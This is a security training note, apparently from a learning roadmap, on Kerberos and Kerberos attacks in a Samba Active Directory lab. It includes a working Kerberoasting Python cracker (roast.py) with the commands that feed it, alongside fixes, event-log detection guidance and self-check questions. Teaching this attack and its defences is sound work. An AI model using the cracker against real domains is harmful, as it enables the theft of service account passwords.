---
title: "Kerberos & Kerberos Attacks"
parent: "[[S03 - Active Directory & Entra ID]]"
order: 2
status: sub-node
difficulty: hard
aliases:
  - "Kerberoasting"
  - "AS-REP roasting"
  - "Golden ticket"
  - "Silver ticket"
  - "Event ID 4769"
  - "krbtgt"
tags: [security, active-directory, kerberos, attacks, detection]
category: Security Roadmap
verified: 2026-12-23
---

# Kerberos & Kerberos Attacks

**Parent:** [[S03 - Active Directory & Entra ID]] | **Track:** [[Security Roadmap]]

> [!info] Sub-Node
> Kerberos is how AD users prove who they are without sending passwords around. It is a good protocol, but it encrypts tickets with keys derived from account passwords, and some of those tickets can be requested by anyone. Kerberoasting turns that into offline password cracking, and it is still one of the most common ways attackers go from "any user" to a privileged service account. You will run it against your Samba lab, crack the password, apply the fix, and read what the domain controller logs.

> [!abstract] What you will be able to do after this note
> - Explain the Kerberos flow: TGT, service tickets, the KDC and the `krbtgt` account
> - Run Kerberoasting in the lab with `kinit`, `kvno` and a Python cracker, and explain why it works
> - Explain AS-REP roasting, golden tickets, silver tickets and pass-the-ticket
> - Read Kerberos events 4768, 4769 and 4771 and their failure codes
> - Fix Kerberoasting with managed service accounts, long passwords and AES-only encryption

> [!tip] Certification mapping
> | Exam | Where this note fits |
> | :--- | :--- |
> | **CompTIA Security+ (SY0-701)** | 2.4 Password attacks; 4.6 Authentication protocols (Kerberos) |
> | **CompTIA CySA+ (CS0-003)** | Identity-based attacks and their indicators |

---

## 1. How Kerberos Works

> [!model] Mental model: a ticket office and stamped tickets
> You prove yourself once to the ticket office (the KDC on a domain controller) and get a day pass (the TGT), stamped with the office's own secret. When you want a service, you show the day pass and get a ticket for that service, locked with the **service account's password**. The service opens it with its own key and lets you in. Nobody sends a password over the network; but whoever holds a ticket holds something encrypted with a password.

```flow
title: Kerberos in an AD domain
user | logs on with a password
-> AS-REQ + pre-authentication (event 4768)
KDC on the DC | checks the password
-> TGT, encrypted with the krbtgt key
user | asks for a service ticket
-> TGS-REQ (event 4769)
KDC | finds the account with that SPN
-> service ticket, encrypted with the service account's key
service | decrypts it and lets the user in
```

- **KDC**: the Key Distribution Center, on every DC.
- **`krbtgt`**: the account whose key encrypts every TGT. Its key forges anything.
- **SPN** (service principal name): the name of a service, like `MSSQLSvc/sql01.corp.lab:1433`, registered on the account that runs it.
- **Pre-authentication**: the user encrypts a timestamp with their key first, so the KDC only answers people who know the password.
- **Encryption types**: AES256 (`0x12`, strong) and the old RC4-HMAC (`0x17`, its key is the password's NT hash, fast to crack).

---

## 2. Lab: Kerberoasting

**Step 1: get tickets as an ordinary user.** In the Samba lab from [[Active Directory Fundamentals]], log on as `bob` and ask for the SQL service ticket, which any domain user is allowed to do:

```bash
export KRB5CCNAME=FILE:$HOME/bob.ccache
kinit bob@CORP.LAB                           # password: Bob-Lab-2026!
kvno MSSQLSvc/sql01.corp.lab:1433@CORP.LAB    # request the service ticket
klist -e                                     # show tickets and encryption types
```

**Step 2: crack it offline.** The ticket's encrypted part can only be decrypted with `svc-sql`'s key. Try passwords against it on your own machine; the DC never sees the guesses. This script uses impacket's Kerberos code (`pip install impacket` in a virtual environment):

```python
"""roast.py CCACHE WORDLIST: try passwords against an RC4 (etype 23) service ticket.
Kerberoasting, offline: no packets are sent; wrong guesses leave no trace on the DC.
Needs: pip install impacket"""
import sys, hmac, hashlib
from impacket.krb5.ccache import CCache
from impacket.krb5.asn1 import Ticket
from impacket.krb5.crypto import Key, _enctype_table
from pyasn1.codec.der import decoder
from Cryptodome.Hash import MD4

cc = CCache.loadFile(sys.argv[1])
for cred in cc.credentials:
    server = cred["server"].prettyPrint().decode()
    if server.startswith("krbtgt/"):
        continue
    tkt = decoder.decode(cred.ticket["data"], asn1Spec=Ticket())[0]
    etype = int(tkt["enc-part"]["etype"])
    cipher = bytes(tkt["enc-part"]["cipher"])
    print(f"ticket for {server}, etype {etype}, {len(cipher)} bytes of ciphertext")
    if etype != 23:
        print("  not RC4: needs the far slower AES attack"); continue
    for n, word in enumerate(open(sys.argv[2], encoding="utf-8"), 1):
        pw = word.rstrip("\n")
        nt = MD4.new(pw.encode("utf-16-le")).digest()          # RC4 key = NT hash of the password
        try:
            _enctype_table[23].decrypt(Key(23, nt), 2, cipher)  # key usage 2 = ticket
        except Exception:
            continue                                            # checksum failed: wrong password
        print(f"  cracked after {n} guesses: {pw!r}"); break
    else:
        print("  not in the wordlist")
```

```bash
printf '%s\n' Password1 Welcome2024 Spring2024 'Winter2025!' Autumn2023 Company123 Summer2024 'P@ssw0rd' > words.txt
python3 roast.py $HOME/bob.ccache words.txt
```

Real attackers use the same idea with `hashcat` and wordlists of billions of passwords on GPUs; impacket's `GetUserSPNs.py` and Rubeus automate step 1.

**Step 3: the fix.** Allow only AES for the service account and request the ticket again:

```bash
cat > aes.ldif <<'LDIF'
dn: CN=svc-sql,CN=Users,DC=corp,DC=lab
changetype: modify
replace: msDS-SupportedEncryptionTypes
msDS-SupportedEncryptionTypes: 24
LDIF
sudo ldbmodify -H /var/lib/samba/private/sam.ldb aes.ldif
kdestroy; kinit bob@CORP.LAB; kvno MSSQLSvc/sql01.corp.lab:1433@CORP.LAB
python3 roast.py $HOME/bob.ccache words.txt
```

`24` means AES128 + AES256. AES tickets can still be cracked, just far more slowly, so the real fix is a password no wordlist contains:

- **Group Managed Service Accounts (gMSA)**, and on Windows Server 2025 **delegated Managed Service Accounts (dMSA)**: AD sets and rotates a 120-character random password. Kerberoasting them is pointless.
- For accounts that must stay normal users: 25+ random characters, rotated, and no admin rights.
- Disable RC4 across the domain once nothing needs it. Since the 2026 Windows updates (CVE-2026-20833) domain controllers default to AES-only for accounts without explicit encryption types; KDCSVC events 201 and 205 in the System log show what still asks for RC4, and an account that still gets RC4 tickets had it allowed on purpose in `msDS-SupportedEncryptionTypes`.

**Practice:**

- [ ] Run the three steps and note the encryption type of each ticket in `klist -e` before and after the fix
- [ ] Add `Summer2024` variations (`Summer2024!`, `summer2024`) to a bigger list and explain why "Season+Year" passwords fall first
- [ ] Find every account with an SPN in your lab and write which ones should become gMSAs

---

## 3. The Other Kerberos Attacks

| Attack | What the attacker needs | What they get | Main fix |
| :--- | :--- | :--- | :--- |
| **Kerberoasting** | Any domain account | The password of service accounts with SPNs | gMSA/dMSA, long passwords, AES only |
| **AS-REP roasting** | Nothing but the username | The password of accounts with pre-authentication disabled | Never disable pre-authentication; find them with LDAP (first note) |
| **Password spraying** | A list of usernames | Accounts with common passwords | Banned password lists, MFA, smart lockout, detection |
| **Pass-the-ticket** | A stolen ticket from memory | That user's access until the ticket expires | Credential Guard, short ticket lifetimes, tiering |
| **Silver ticket** | A service account's key | Forged tickets to that service only, never seen by the KDC | Long managed passwords, PAC validation |
| **Golden ticket** | The `krbtgt` key (from DCSync or a DC) | Forged TGTs for any user, as any group | Protect DCs; reset `krbtgt` **twice** after a compromise |

In this lab Samba's KDC kept demanding pre-authentication from `carol` even with the flag set, so AS-REP roasting could not be shown here; Windows DCs honour the flag, and the LDAP query from the first note finds such accounts.

---

## 4. Reading Kerberos Events

On Windows DCs (with *Audit Kerberos Authentication Service* and *Kerberos Service Ticket Operations* enabled):

| Event | Means | Useful fields |
| :--- | :--- | :--- |
| **4768** | A TGT was requested (logon to the domain) | `Status`, `IpAddress`, `TicketEncryptionType`, `PreAuthType` |
| **4769** | A service ticket was requested | `ServiceName`, `TicketEncryptionType`, `IpAddress` |
| **4771** | Kerberos pre-authentication failed | `Status` |

Status codes: `0x0` success, `0x6` unknown user, `0x12` account disabled or locked, `0x18` wrong password, `0x25` clock skew too great.

**Detecting Kerberoasting**: 4769 with `TicketEncryptionType` `0x17` (RC4) in a domain that otherwise uses AES, especially one account requesting tickets for many different SPNs in a short time. A **honey SPN** (a fake service account with an SPN that nothing legitimate uses) gives a near-zero false positive alert: any ticket request for it is an attacker mapping the domain.

Samba's JSON audit log records the ticket request too, with the service and the account, though not the encryption type. With default settings it lands in `/var/log/samba/log.samba` (if `smb.conf` sends logs to syslog, read the journal instead):

```bash
sudo grep -o '{"timestamp".*' /var/log/samba/log.samba | \
  jq -c 'select(.type=="KDC Authorization") | ."KDC Authorization" | {serviceDescription, account, remoteAddress}'
```

---

## 5. What You Will Stumble Upon at Work

- **Service accounts from a 2012 install** with an SPN, Domain Admin rights and the same password since then: the classic Kerberoasting jackpot.
- **"We can't change that password, nobody knows what uses it"**: find out from 4769 events which hosts request tickets for it, then migrate to a gMSA.
- **RC4 still enabled** because one old appliance needs it.
- **Clock skew** errors (`0x25`): Kerberos needs clocks within 5 minutes; NTP problems look like authentication failures.
- **Honey accounts and SPNs** as cheap, high-confidence detections.

---

## Read the Output

Real output from the lab and from real domain controller logs (EVTX-ATTACK-SAMPLES, converted as in [[Windows Security Event Logs]] with the script in [[AD Attack Paths]]). Work out what it means, then open the explanation. These also appear in Flashcards under *Read the output*.

> [!output] bob's tickets. Why is the second one a problem?
> ```text
> 12/18/26 16:59:29  12/19/26 02:59:29  krbtgt/CORP.LAB@CORP.LAB
> 	renew until 12/19/26 16:59:29, Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96
> 12/18/26 16:59:29  12/19/26 02:59:29  MSSQLSvc/sql01.corp.lab:1433@CORP.LAB
> 	renew until 12/19/26 16:59:29, Etype (skey, tkt): aes256-cts-hmac-sha1-96, DEPRECATED:arcfour-hmac
> ```
> bob's own TGT uses AES256, but the SQL service ticket (`tkt`) is encrypted with RC4 (`arcfour-hmac`), because the service account had no encryption types set and the KDC fell back to RC4. The RC4 key is simply the NT hash of `svc-sql`'s password, so the ticket can be cracked offline at high speed.

> [!output] The cracker's result. How long did it take, and what did the DC see?
> ```text
> ticket for MSSQLSvc/sql01.corp.lab:1433@CORP.LAB, etype 23, 1076 bytes of ciphertext
>   cracked after 7 guesses: 'Summer2024'
> ```
> Etype 23 is RC4. A "Season+Year" password was the seventh guess, in a fraction of a second. The DC saw only one normal ticket request; every guess happened offline. That is why prevention (gMSA, long random passwords) matters more than detection here.

> [!output] After setting `msDS-SupportedEncryptionTypes` to 24:
> ```text
> ticket for MSSQLSvc/sql01.corp.lab:1433@CORP.LAB, etype 18, 1072 bytes of ciphertext
>   not RC4: needs the far slower AES attack
> ```
> The ticket is now AES256 (etype 18), which makes cracking much slower per guess, but a weak password still falls eventually. Treat AES-only as a speed bump and the long managed password as the fix.

> [!output] Kerberos events on a DC within one second. What happened?
> ```text
> 20:29:36 4768 HD01 from 172.16.66.1 status 0x6
> 20:29:36 4768 admin from 172.16.66.1 status 0x6
> 20:29:36 4768 svc-02 from 172.16.66.1 status 0x6
> 20:29:36 4771 Administrator from 172.16.66.1 status 0x18
> 20:29:36 4771 backdoor from 172.16.66.1 status 0x18
> 20:29:36 4768 normal from 172.16.66.1 status 0x0
> ```
> One address tried many usernames in the same second: password spraying over Kerberos. `0x6` means the user does not exist (the attacker is guessing names too), `0x18` means a wrong password for a real account (`Administrator`, and a suspicious `backdoor`), and `0x0` for `normal` means a password **worked**. That last line makes it an incident: reset `normal`'s password, revoke its sessions and investigate who `backdoor` is.

---

## Self-Check Questions

> [!question]- 1. What is a TGT, and which key encrypts it?
> The ticket-granting ticket a user receives after logging on; it is encrypted with the `krbtgt` account's key.

> [!question]- 2. Which key encrypts a service ticket?
> The key of the account that owns the service's SPN.

> [!question]- 3. Why can any domain user Kerberoast?
> Any authenticated user may request a service ticket for any SPN, and the ticket is encrypted with the service account's password-derived key, which can be attacked offline.

> [!question]- 4. Why is RC4 worse than AES for service tickets?
> The RC4 key is the password's NT hash with no salt or slow key derivation, so guesses are very fast.

> [!question]- 5. What is the real fix for Kerberoasting?
> Managed service accounts (gMSA or dMSA) or long random passwords, plus AES-only encryption and no unnecessary admin rights.

> [!question]- 6. What does AS-REP roasting need?
> Only a username of an account with Kerberos pre-authentication disabled.

> [!question]- 7. What is a golden ticket, and how do you recover from one?
> A TGT forged with the stolen `krbtgt` key, valid for any user. Reset the `krbtgt` password twice (with a wait for replication between) and rebuild trust in the DCs.

> [!question]- 8. What do 4768 status `0x6` and 4771 status `0x18` mean?
> Unknown user; wrong password for an existing user.

> [!question]- 9. How does a honey SPN detect attackers?
> It is a fake service no legitimate client uses, so any 4769 request for it is someone enumerating SPNs.

> [!question]- 10. What field in 4769 points to Kerberoasting?
> `TicketEncryptionType` `0x17` (RC4), especially many different services requested by one account quickly.

---

## Quick Cheat Sheet

| Goal | Command or fact |
| :--- | :--- |
| Log on as a user | `kinit user@REALM` |
| Request a service ticket | `kvno SPN@REALM` |
| Show tickets and encryption | `klist -e` |
| Forget tickets | `kdestroy` |
| AES only for an account | `msDS-SupportedEncryptionTypes: 24` |
| Events | 4768 TGT, 4769 service ticket, 4771 pre-auth failed |
| Status codes | `0x0` ok, `0x6` no user, `0x12` disabled/locked, `0x18` bad password, `0x25` clock skew |
| Encryption types | `0x12` AES256, `0x11` AES128, `0x17` RC4 |
| After krbtgt compromise | reset krbtgt twice |

---

## Connections

- **Parent:** [[S03 - Active Directory & Entra ID]]
- **Related:** [[Active Directory Fundamentals]], [[AD Attack Paths]], [[Time, Hostname & Locale]], [[Windows Security Event Logs]]
